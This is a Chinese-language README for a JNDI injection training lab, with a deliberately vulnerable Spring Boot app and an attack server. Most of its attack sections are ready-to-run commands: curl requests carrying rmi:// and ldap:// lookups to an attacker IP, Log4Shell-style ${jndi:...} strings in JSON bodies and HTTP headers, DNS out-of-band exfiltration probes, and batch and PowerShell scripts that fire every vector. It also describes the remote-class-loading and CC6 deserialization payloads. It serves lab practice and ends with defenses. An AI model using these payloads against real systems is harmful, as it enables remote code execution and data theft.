# JNDI Injection 全场景靶场

## 环境信息

| 项目 | 版本 | 路径 |
|------|------|------|
| JDK | 1.8.0_65 | `D:\environment\java8u65\jdk` |
| Maven | 3.9.15 | `D:\environment\apache-maven-3.9.15` |
| Spring Boot | 2.3.12.RELEASE | — |
| Commons Collections | 3.2.1 | — |
| OS | Windows 10 Pro | 19045 |

### JDK 8u65 关键默认值

```
com.sun.jndi.rmi.object.trustURLCodebase  = true   ← RMI 远程类加载可直接利用
com.sun.jndi.ldap.object.trustURLCodebase = false  ← LDAP 需用反序列化绕过
```

---

## 零、业务背景：这个靶场模拟的是什么

靶场模拟的是一个 **2015 年前后的大型企业内部 Java 系统**，架构模式是当时主流的 **分布式企业服务总线（ESB）+ 统一身份平台**。在那个年代：

- RMI 是微服务注册发现的主流方案（Spring Boot 还没普及）
- LDAP（Active Directory）是企业身份目录的事实标准
- JNDI 是 Java 访问以上服务的**唯一统一 API**
- 没人觉得 `InitialContext.lookup(用户输入)` 是个安全问题

整个系统拆成五个业务子系统，下面逐个说明正常用法和对应的注入点。

---

### 业务一：用户目录服务 — UserController

**模拟场景：** 企业有统一的 LDAP 目录（如 Active Directory），存储着数万员工的工号、部门、邮箱、上下级关系。内部 OA 系统需要查某个员工的上级是谁、在哪个部门。

**正常调用方式：**

```
GET /api/users/lookup?username=zhangsan

内部执行：
  InitialContext.lookup("ldap://user-directory/cn=zhangsan,ou=users,dc=corp,dc=com")

返回结果：
  {cn: "张三", mail: "zhangsan@corp.com", department: "研发部", manager: "李四"}
```

**真实世界对应：** Spring Security 的 LDAP 认证模块。用户登录时，Spring 查到用户输入的工号，拼接成 LDAP DN，通过 JNDI 去 AD 服务器上校验密码。

**注入点在哪里：** `username` 参数被直接拼进 LDAP URL。正常传入 `zhangsan`，攻击者传入 `rmi://evil.com:1099/Exploit` 来劫持查询目标。

---

### 业务二：分布式配置中心 — ConfigController

**模拟场景：** 多个微服务实例（订单服务、支付服务、库存服务）启动时，从 RMI 注册中心拉取各自的配置——数据库连接串、线程池大小、限流阈值等。

**正常调用方式：**

```
GET /api/config/rmi?host=config-master&name=payment-service/db-url

内部执行：
  InitialContext.lookup("rmi://config-master/payment-service/db-url")

返回结果：
  "jdbc:mysql://db.internal:3306/payment?maxPoolSize=50"
```

**真实世界对应：** Java EE 时代的 RMI Naming 配置下发，以及后来的 JMX 管理接口。运维在配置中心改了参数，各节点通过 JNDI 定时拉取最新值。

**注入点在哪里：** `host` 和 `name` 参数完全可控。攻击者把 `host` 改成自己的 IP，把 `name` 改成恶意 Reference 的绑定名。

---

### 业务三：API 网关 / 服务路由 — GatewayController

**模拟场景：** 网关收到前端请求 "给订单服务发消息"，需要先通过 JNDI 查到"订单服务"在哪个 IP 哪个端口，然后把请求转发过去。

**正常调用方式：**

```
GET /api/gateway/route?service=order-service

内部执行：
  InitialContext.lookup("rmi://service-registry/order-service")

返回结果：
  "192.168.10.5:9001"    （订单服务集群中某个节点的实际地址）

然后网关把请求代理到 192.168.10.5:9001。
```

**真实世界对应：** 类似 Spring Cloud Eureka / Alibaba Nacos 的服务发现机制，只是底层注册表用的是 RMI Naming。网关拿到下游地址后做 HTTP 反向代理。

**注入点在哪里：** `service` 参数拼进 RMI URL。正常是 `order-service`，攻击者传完整的 `rmi://evil.com:1099/evil`。

---

### 业务四：消息队列消费 — MessageController

**模拟场景：** JMS 规范（Java Message Service）中，Queue 和 Topic 的物理地址是通过 JNDI Name 来查找的。消息生产者往 `queue/orders` 发消息时，先通过 JNDI 查到 queue/orders 对应的物理连接，再连接 ActiveMQ / IBM MQ 投递。

消费者收到消息后，根据消息头中的 `replyTo` 字段找到回复队列的物理地址，把处理结果发回去。

**正常调用方式：**

```
POST /api/messages/process
Body: {
  "resource": "ldap://jms-directory/queue/order-queue",
  "data": "新订单 #12345"
}

内部执行：
  InitialContext.lookup("ldap://jms-directory/queue/order-queue")

返回结果：
  javax.jms.Queue 对象（包含物理连接信息）
```

**真实世界对应：** JMS 1.1 规范的标准用法——JNDI 作为 JMS 资源查找的统一入口。WebLogic、WebSphere、JBoss 等 Java EE 容器全部是这么做的。

**注入点在哪里：** JSON body 中的 `resource`、`replyTo`、`destination` 字段完全由调用方控制，直接送入 `InitialContext.lookup()`。

---

### 业务五：日志管道 — LogController

**模拟场景：** Log4j2 设计 `${jndi:...}` 这个功能的**原本目的**是让日志消息里可以动态引用外部配置。比如运维把 syslog 服务器的地址配在 LDAP 上，日志中出现 `${jndi:ldap://config/syslog-server}` 时就自动解析成实际的 IP 地址写到日志里。

**正常调用方式：**

```
POST /api/logs
Body: {
  "level": "INFO",
  "message": "连接 syslog 服务器 ${jndi:ldap://internal-config/syslog-host}",
  "source": "monitoring"
}

内部执行：
  正则匹配到 ${jndi:ldap://internal-config/syslog-host}
  → InitialContext.lookup("ldap://internal-config/syslog-host")
  → 返回 "10.0.0.55"
  → 日志输出: "连接 syslog 服务器 10.0.0.55"
```

**真实世界对应：** 就是 CVE-2021-44228（Log4Shell）利用的那个功能——Message Lookup。Log4j2 本意是让日志系统能动态关联外部命名服务，没想到 `${jndi:...}` 会被攻击者注入恶意 URL。

**注入点在哪里：** 日志消息体中嵌入的 `${jndi:ldap://attacker/Evil}` 被正则提取后直接 lookup。

---

### 业务六：请求日志过滤器 — RequestLoggingFilter

**模拟场景：** 运维需要记录每个 HTTP 请求的来源（User-Agent、客户端 IP），写入 ELK 日志系统。如果日志框架开启了 JNDI Lookup 功能（Log4j2 默认开启），那么 User-Agent 头里的 `${jndi:...}` 就会被解析。

**真实世界对应：** Log4Shell 在实际攻击中最常见的利用路径——攻击者把 JNDI URL 放在 User-Agent、X-Forwarded-For 等 HTTP 头里，因为这些头几乎一定会被日志框架记录。

**注入点在哪里：** `User-Agent`、`X-Forwarded-For`、`X-Real-IP` 三个 HTTP 头。

---

### 一句话总结

五个业务模块覆盖了 2015 年企业 Java 系统的标准技术栈：**LDAP 做身份、RMI 做注册、JNDI 做统一入口**。攻击的本质是：这些原本应该查"张三"、查"order-service"的参数，被人替换成了 `rmi://evil.com:1099/EvilObject`。系统无法区分 "合法 LDAP 查询" 和 "指向恶意服务器的 JNDI URL"。

---

## 项目结构

```
Jndi/
├── pom.xml                          # 父 POM（多模块）
├── README.md                        # 本文档
├── vulnerable-app/                  # 靶场 Web 应用（Spring Boot）
│   └── src/main/java/com/jndilab/vuln/
│       ├── VulnerableApplication.java        # 启动入口
│       ├── config/JndiConfig.java            # JNDI 配置打印
│       ├── controller/
│       │   ├── UserController.java           # 用户目录查询
│       │   ├── ConfigController.java         # 配置服务
│       │   ├── LogController.java            # 日志管道
│       │   ├── MessageController.java        # 消息队列消费
│       │   └── GatewayController.java        # API 网关路由
│       ├── service/JndiLookupService.java    # 全部 JNDI 查询模式
│       ├── model/LogEntry.java               # 日志模型
│       └── filter/RequestLoggingFilter.java  # 请求头注入点
└── attack-server/                   # 攻击工具集
    └── src/main/java/com/jndilab/attack/
        ├── AttackServerMain.java             # 总控启动器
        ├── EvilObject.java                   # 恶意类（弹计算器）
        ├── HttpServer.java                   # HTTP 载荷托管
        ├── RmiServer.java                    # RMI Reference 服务
        ├── LdapServer.java                   # LDAP Reference + 反序列化
        └── GadgetGenerator.java              # CC6 反序列化载荷生成
```

---

## 一、靶场覆盖的 JNDI 注入类型全景

### 1.1 按注入点分类（15 个接口 / 6 个业务场景）

| # | 业务模块 | 接口 | 注入模式 |
|---|---------|------|---------|
| 1 | 用户目录 | `GET /api/users/lookup?username=` | 字符串拼接 `"ldap://dir/cn="+input+",ou=users"` |
| 2 | 用户目录 | `GET /api/users/direct?url=` | 完整 URL 控制 |
| 3 | 用户目录 | `GET /api/users/protocol?type=&addr=` | 协议+地址拼接 |
| 4 | 配置中心 | `GET /api/config/get?key=` | LDAP 前缀拼接 |
| 5 | 配置中心 | `GET /api/config/rmi?host=&name=` | RMI 拼接 |
| 6 | 配置中心 | `GET /api/config/raw?url=` | 完整 URL |
| 7 | 日志管道 | `POST /api/logs` (JSON body) | `${jndi:...}` 插值（Log4j 风格） |
| 8 | 日志管道 | `GET /api/logs/lookup?msg=` | 直接 URL |
| 9 | 消息队列 | `POST /api/messages/process` (JSON body) | resource 字段送入 lookup |
| 10 | 消息队列 | `POST /api/messages/headers` (JSON body) | replyTo / destination 字段 |
| 11 | API 网关 | `GET /api/gateway/route?service=` | `"rmi://reg/"+input` 拼接 |
| 12 | API 网关 | `GET /api/gateway/dns?domain=` | DNS JNDI 查询 |
| 13 | API 网关 | `GET /api/gateway/discover?url=` | 完整 URL |
| 14 | 请求过滤 | 所有请求的 `User-Agent` 头 | Header → JNDI lookup |
| 15 | 请求过滤 | 所有请求的 `X-Forwarded-For`、`X-Real-IP` 头 | Header → JNDI lookup |

### 1.2 按 JNDI 查询模式分类（8 种代码模式）

| # | 代码模式 | 对应方法 | 说明 |
|---|---------|---------|------|
| 1 | `InitialContext.lookup(url)` | `direct()` | 最直接的全 URL 查询 |
| 2 | `InitialContext.lookup("prefix"+input)` | `prefixLdap()` | 前缀拼接 |
| 3 | `InitialContext.lookup(input+"suffix")` | `suffixLookup()` | 后缀拼接 |
| 4 | `InitialContext.lookup(p+"://"+input)` | `protocolLookup()` | 协议动态拼接 |
| 5 | `InitialContext.lookup(new CompositeName(input))` | `nameLookup()` | Name 对象查询 |
| 6 | `ctx.lookup(base); sub.lookup(input)` | `contextStep()` | 两步上下文查询 |
| 7 | `DirContext.search(base, filter, null)` | `search()` | 目录搜索 |
| 8 | `InitialDirContext(env).lookup(domain)` | `dns()` | DNS 专用查询 |

### 1.3 按协议分类

| 协议 | JDK 8u65 默认可利用性 | 攻击方式 |
|------|---------------------|---------|
| `rmi://` | **可直接利用** | RMI Reference → 远程类加载 |
| `ldap://` | 需要反序列化绕过 | LDAP Reference + javaSerializedData |
| `ldaps://` | 同 ldap | 同 LDAP |
| `dns://` | OOB 外带数据 | DNS 查询到攻击者服务器 |
| `iiop://` | 需额外依赖 | CORBA 命名服务 |

---

## 二、快速启动

### 2.0 前置：修复 JDK 8u65 的 SSL 证书（必须执行一次）

JDK 8u65（2015 年发布）的 cacerts 密钥库缺少 Let's Encrypt 的 ISRG Root X1 根证书，
导致无法通过 HTTPS 连接 Maven Central 下载依赖。

**步骤 1：下载 ISRG Root X1 证书**

打开 Git Bash，执行：

```bash
curl -sSL -o /tmp/isrgrootx1.pem https://letsencrypt.org/certs/isrgrootx1.pem
```

> 如果你的 Windows 10 没有 Git Bash，也可以用 PowerShell：
> ```powershell
> Invoke-WebRequest -Uri "https://letsencrypt.org/certs/isrgrootx1.pem" -OutFile "$env:TEMP\isrgrootx1.pem"
> ```

**步骤 2：导入证书到 JDK**

打开 cmd（命令提示符），执行：

```cmd
keytool -import -trustcacerts ^
    -keystore "D:\environment\java8u65\jdk\jre\lib\security\cacerts" ^
    -storepass changeit -noprompt -alias isrgrootx1 ^
    -file "%TEMP%\isrgrootx1.pem"
```

> 注意：Windows cmd 的换行符是 `^`，不是 Linux 的 `\`。
> cacerts 默认密码是 `changeit`。

验证导入：

```cmd
keytool -list -keystore "D:\environment\java8u65\jdk\jre\lib\security\cacerts" -storepass changeit | findstr isrgrootx1
```

### 2.1 编译

在项目根目录打开 cmd：

```cmd
cd /d D:\environment\products\java\Jndi
mvn clean compile -DskipTests
```

> 如果用 Git Bash，路径写法是 `cd /d/environment/products/java/Jndi`。

### 2.2 启动靶场应用

开一个 cmd 窗口：

```cmd
cd /d D:\environment\products\java\Jndi\vulnerable-app
mvn spring-boot:run
```

看到 `Started VulnerableApplication` 即启动成功，访问 `http://localhost:8080`。

### 2.3 启动攻击服务器

开另一个 cmd 窗口。**先打到 jar 包，再启动**（两步）：

```cmd
:: 第一步：编译并打包
cd /d D:\environment\products\java\Jndi\attack-server
mvn compile assembly:single -DskipTests

:: 第二步：生成 classpath 文件，然后启动
mvn dependency:build-classpath -q -DincludeScope=runtime -Dmdep.outputFile=cp.txt
set /p CP=<cp.txt
java -cp "target\classes;%CP%" com.jndilab.attack.AttackServerMain
```

启动后输出：

```
==================================================
  JNDI Attack Toolkit
==================================================
  Attacker IP : 192.168.x.x       ← 记下这个 IP
  HTTP  port  : 8088
  RMI   port  : 1099
  LDAP  port  : 1389
  Command     : calc.exe
==================================================
[+] Payload generated: 1168 bytes
[HTTP] Payload server started on port 8088
[RMI] Registry started on port 1099
[LDAP] Attack server started on port 1389
```

> 如果要自定义命令，传参数：
> ```cmd
> java -cp "target\classes;%CP%" com.jndilab.attack.AttackServerMain 8888 1199 8389 notepad.exe
> ```
> 四个参数依次是：HTTP端口、RMI端口、LDAP端口、要执行的命令。

---

## 三、攻击利用详解

> 以下示例中的 `攻击者IP` 请替换为攻击服务器启动时打印的 IP（如 `192.168.1.2`）。
> curl 命令在 Windows 10 自带的 cmd 或 PowerShell 中均可直接运行（1803 版本起内置 curl.exe）。

### 3.1 攻击方式一：RMI 远程类加载（JDK 8u65 默认可用）

**原理：** JDK 8u65 的 `com.sun.jndi.rmi.object.trustURLCodebase=true`（默认值），JNDI 客户端收到 RMI Reference 后会从 `codebase` URL 下载工厂类并实例化。

**攻击流程：**

```
靶场应用 (victim)              RMI Server (1099)        HTTP Server (8088)
    |                                |                        |
    |-- InitialContext.lookup ------>|                        |
    |   ("rmi://attacker/evil")      |                        |
    |                                |                        |
    |<-- JNDI Reference -------------|                        |
    |   (className=EvilObject,       |                        |
    |    codebase=http://attacker:8088/)                      |
    |                                |                        |
    |-- HTTP GET /EvilObject.class -------------------------->|
    |<-- EvilObject.class bytes ------------------------------|
    |                                |                        |
    |-- ClassLoader 加载类 ----------> RCE!（calc.exe 弹出）   |
```

**攻击命令：**

```cmd
:: 方式 A: 用户目录直连（完整 URL 控制）
curl "http://localhost:8080/api/users/direct?url=rmi://攻击者IP:1099/evil"

:: 方式 B: 配置中心 RMI
curl "http://localhost:8080/api/config/rmi?host=攻击者IP&name=evil"

:: 方式 C: 配置中心 raw
curl "http://localhost:8080/api/config/raw?url=rmi://攻击者IP:1099/evil"

:: 方式 D: 网关路由拼接
curl "http://localhost:8080/api/gateway/route?service=rmi://攻击者IP:1099/evil"

:: 方式 E: 网关发现
curl "http://localhost:8080/api/gateway/discover?url=rmi://攻击者IP:1099/evil"

:: 方式 F: 用户协议选择
curl "http://localhost:8080/api/users/protocol?type=rmi&addr=攻击者IP:1099/evil"

:: 方式 G: 日志 lookup
curl "http://localhost:8080/api/logs/lookup?msg=rmi://攻击者IP:1099/evil"

:: 方式 H: 消息队列 resource 字段
curl -X POST "http://localhost:8080/api/messages/process" ^
    -H "Content-Type: application/json" ^
    -d "{\"resource\":\"rmi://攻击者IP:1099/evil\"}"

:: 方式 I: 消息队列 replyTo 字段
curl -X POST "http://localhost:8080/api/messages/headers" ^
    -H "Content-Type: application/json" ^
    -d "{\"replyTo\":\"rmi://攻击者IP:1099/evil\"}"

:: 方式 J: User-Agent 头注入
curl -H "User-Agent: rmi://攻击者IP:1099/evil" ^
    "http://localhost:8080/api/users/lookup?username=test"

:: 方式 K: X-Forwarded-For 头注入
curl -H "X-Forwarded-For: rmi://攻击者IP:1099/evil" ^
    "http://localhost:8080/api/users/lookup?username=test"

:: 方式 L: X-Real-IP 头注入
curl -H "X-Real-IP: rmi://攻击者IP:1099/evil" ^
    "http://localhost:8080/api/users/lookup?username=test"
```

### 3.2 攻击方式二：LDAP 反序列化（绕过 trustURLCodebase）

**原理：** LDAP 的 `trustURLCodebase` 默认为 `false`，但 LDAP 协议的 `javaSerializedData` 属性会被 JNDI 客户端直接反序列化，**不受 trustURLCodebase 限制**。如果目标 classpath 中存在可利用的 gadget chain（本靶场引入了 Commons Collections 3.2.1），即可 RCE。

**攻击流程：**

```
靶场应用 (victim)                    LDAP Server (1389)
    |                                      |
    |-- InitialContext.lookup ------------>|
    |   ("ldap://attacker/dc=...)          |
    |                                      |
    |<-- SearchResultEntry ----------------|
    |   (javaSerializedData=               |
    |    <CC6_gadget_chain>)               |
    |                                      |
    |-- ObjectInputStream.readObject() --> RCE!（calc.exe 弹出）
```

> 攻击服务器已同时启动 RMI 和 LDAP，无需额外配置。LDAP 返回的条目同时包含
> `javaCodeBase`（远程类加载）和 `javaSerializedData`（反序列化）两个攻击向量。

**攻击命令：**

```cmd
:: 用户目录直连
curl "http://localhost:8080/api/users/direct?url=ldap://攻击者IP:1389/dc=attacker,dc=com"

:: 用户协议选择
curl "http://localhost:8080/api/users/protocol?type=ldap&addr=攻击者IP:1389/dc=attacker,dc=com"

:: 配置中心 raw
curl "http://localhost:8080/api/config/raw?url=ldap://攻击者IP:1389/dc=attacker,dc=com"

:: 日志 lookup
curl "http://localhost:8080/api/logs/lookup?msg=ldap://攻击者IP:1389/dc=attacker,dc=com"

:: 网关发现
curl "http://localhost:8080/api/gateway/discover?url=ldap://攻击者IP:1389/dc=attacker,dc=com"

:: 消息队列
curl -X POST "http://localhost:8080/api/messages/process" ^
    -H "Content-Type: application/json" ^
    -d "{\"resource\":\"ldap://攻击者IP:1389/dc=attacker,dc=com\"}"

:: Header 注入
curl -H "User-Agent: ldap://攻击者IP:1389/dc=attacker,dc=com" ^
    "http://localhost:8080/api/users/lookup?username=test"
```

### 3.3 攻击方式三：Log4j 风格注入 —— ${jndi:...} 插值

**原理：** 模拟 Log4j2 的 Message Lookup 功能。日志消息中的 `${jndi:ldap://...}` 占位符被正则提取后送入 `InitialContext.lookup()`。

```cmd
:: RMI 版本
curl -X POST "http://localhost:8080/api/logs" ^
    -H "Content-Type: application/json" ^
    -d "{\"level\":\"INFO\",\"message\":\"User ${jndi:rmi://攻击者IP:1099/evil} logged in\",\"source\":\"auth\"}"

:: LDAP 版本
curl -X POST "http://localhost:8080/api/logs" ^
    -H "Content-Type: application/json" ^
    -d "{\"level\":\"WARN\",\"message\":\"Failed login from ${jndi:ldap://攻击者IP:1389/dc=attacker,dc=com}\",\"source\":\"security\"}"

:: DNS OOB 探测
curl -X POST "http://localhost:8080/api/logs" ^
    -H "Content-Type: application/json" ^
    -d "{\"level\":\"DEBUG\",\"message\":\"Processing ${jndi:dns://your-dnslog-server.com/check}\",\"source\":\"scheduler\"}"
```

### 3.4 攻击方式四：DNS OOB 外带数据

**原理：** 使用 DNS 协议进行 JNDI 查询，将敏感数据编码到域名子域中。攻击者在 DNS 服务器上接收查询日志，达到 OOB（Out-of-Band）信息外带——这在不出网但能出 DNS 的内网环境中特别有用。

```cmd
:: 直接 DNS 查询
curl "http://localhost:8080/api/gateway/dns?domain=leaked-data.your-dnslog.com"

:: 完整 URL 模式
curl "http://localhost:8080/api/users/direct?url=dns://your-dnslog.com/ping"
```

### 3.5 攻击方式五：LDAP 远程类加载（需手动开启）

**仅在** 目标应用显式设置了 `com.sun.jndi.ldap.object.trustURLCodebase=true` 时有效。

在 `JndiConfig.java` 中取消注释：

```java
System.setProperty("com.sun.jndi.ldap.object.trustURLCodebase", "true");
```

重启应用后，LDAP 也能像 RMI 一样进行远程类加载：

```cmd
curl "http://localhost:8080/api/users/direct?url=ldap://攻击者IP:1389/dc=attacker,dc=com"
```

### 3.6 攻击方式六：间接 / 二次注入

**场景：** 用户输入的 JNDI URL 先被存入数据库，后续由另一个定时任务或后台服务读出并执行 lookup。本靶场通过消息队列接口模拟这一过程。

```cmd
:: 将恶意 URL 存入消息系统，模拟持久化后再被消费的场景
curl -X POST "http://localhost:8080/api/messages/process" ^
    -H "Content-Type: application/json" ^
    -d "{\"resource\":\"rmi://攻击者IP:1099/evil\",\"data\":\"user_input_saved_to_db\"}"
```

---

## 四、EvilObject 载荷行为

| 操作系统 | 行为 |
|---------|------|
| Windows | 弹出 `calc.exe`（计算器） |
| Linux / Mac | 在 `/tmp/` 下创建 `jndi_pwned_<timestamp>` 标记文件 |

恶意代码在 **两个时机** 触发：

1. **类加载时** — `static {}` 静态初始化块。JVM 加载类字节码后立刻执行，不需要实例化。
2. **实例化时** — `getObjectInstance()` 被 JNDI SPI 调用时二次触发。

---

## 五、JDK 版本对照

| JDK 版本 | RMI trustURLCodebase | LDAP trustURLCodebase | 关键变化 |
|----------|---------------------|----------------------|---------|
| < 8u121 | **true** | **true** | RMI + LDAP 均可远程类加载 |
| 8u65 (本环境) | **true** | **false** | RMI 可用，LDAP 需反序列化绕过 |
| 8u121 ~ 8u191 | **false** | **false** | RMI / LDAP 远程类加载均关闭 |
| 8u191+ | **false** | **false** | 额外禁用了 LDAP javaSerializedData |
| 11.0.1+ | **false** | **false** | 同 8u191+ |

---

## 六、所有攻击向量的快速验证脚本

### Windows cmd 版本（保存为 `test_all.bat`）

```batch
@echo off
set ATTACKER=192.168.1.2
REM 请把上面这行的 IP 改成攻击服务器启动时打印的 IP

echo ============ RMI 攻击 ============
curl "http://localhost:8080/api/users/direct?url=rmi://%ATTACKER%:1099/evil"
curl "http://localhost:8080/api/config/rmi?host=%ATTACKER%&name=evil"
curl "http://localhost:8080/api/gateway/route?service=rmi://%ATTACKER%:1099/evil"
curl "http://localhost:8080/api/logs/lookup?msg=rmi://%ATTACKER%:1099/evil"
curl -X POST "http://localhost:8080/api/messages/process" ^
    -H "Content-Type: application/json" ^
    -d "{\"resource\":\"rmi://%ATTACKER%:1099/evil\"}"
curl -H "User-Agent: rmi://%ATTACKER%:1099/evil" ^
    "http://localhost:8080/api/users/lookup?username=test"

echo ============ LDAP 攻击（反序列化） ============
curl "http://localhost:8080/api/users/direct?url=ldap://%ATTACKER%:1389/dc=attacker,dc=com"
curl -X POST "http://localhost:8080/api/messages/process" ^
    -H "Content-Type: application/json" ^
    -d "{\"resource\":\"ldap://%ATTACKER%:1389/dc=attacker,dc=com\"}"
curl -H "User-Agent: ldap://%ATTACKER%:1389/dc=attacker,dc=com" ^
    "http://localhost:8080/api/users/lookup?username=test"

echo ============ Log4j 风格插值 ============
curl -X POST "http://localhost:8080/api/logs" ^
    -H "Content-Type: application/json" ^
    -d "{\"message\":\"${jndi:rmi://%ATTACKER%:1099/evil}\"}"
curl -X POST "http://localhost:8080/api/logs" ^
    -H "Content-Type: application/json" ^
    -d "{\"message\":\"${jndi:ldap://%ATTACKER%:1389/dc=attacker,dc=com}\"}"

echo ============ DNS OOB ============
curl "http://localhost:8080/api/gateway/dns?domain=probe.your-dnslog.com"

echo ============ 全部测试完成 ============
pause
```

### PowerShell 版本（保存为 `test_all.ps1`）

```powershell
$ATTACKER = "192.168.1.2"  # 改成攻击服务器 IP

Write-Host "==== RMI Attack ====" -ForegroundColor Red
curl "http://localhost:8080/api/users/direct?url=rmi://$ATTACKER`:1099/evil"
curl "http://localhost:8080/api/config/rmi?host=$ATTACKER&name=evil"
curl -H "User-Agent: rmi://$ATTACKER`:1099/evil" "http://localhost:8080/api/users/lookup?username=test"

Write-Host "==== LDAP Attack ====" -ForegroundColor Red
curl "http://localhost:8080/api/users/direct?url=ldap://$ATTACKER`:1389/dc=attacker,dc=com"
curl -H "User-Agent: ldap://$ATTACKER`:1389/dc=attacker,dc=com" "http://localhost:8080/api/users/lookup?username=test"

Write-Host "==== Log4j-style ====" -ForegroundColor Red
$body = '{"message":"${jndi:rmi://' + $ATTACKER + ':1099/evil}"}'
curl -X POST "http://localhost:8080/api/logs" -H "Content-Type: application/json" -d $body

Write-Host "==== DNS OOB ====" -ForegroundColor Red
curl "http://localhost:8080/api/gateway/dns?domain=probe.your-dnslog.com"
```

---

## 七、防御措施

1. **升级 JDK** — 至少到 8u191+，彻底禁用远程类加载和 LDAP 反序列化
2. **禁用 JNDI Lookup** — Log4j2 设置 `log4j2.formatMsgNoLookups=true`（2.10.0+）；或升级到 2.17.0+
3. **输入校验** — 对所有用户输入做白名单校验，禁止包含 `://` 的值进入 JNDI API
4. **出站网络控制** — 限制应用服务器出站的 RMI(1099)、LDAP(389/636/1389)、DNS(53) 请求
5. **依赖审计** — 移除不需要的 gadget 链依赖（如旧版 Commons Collections 3.x）
6. **反序列化防火墙** — 使用 `jdk.serialFilter` 限制可反序列化的类
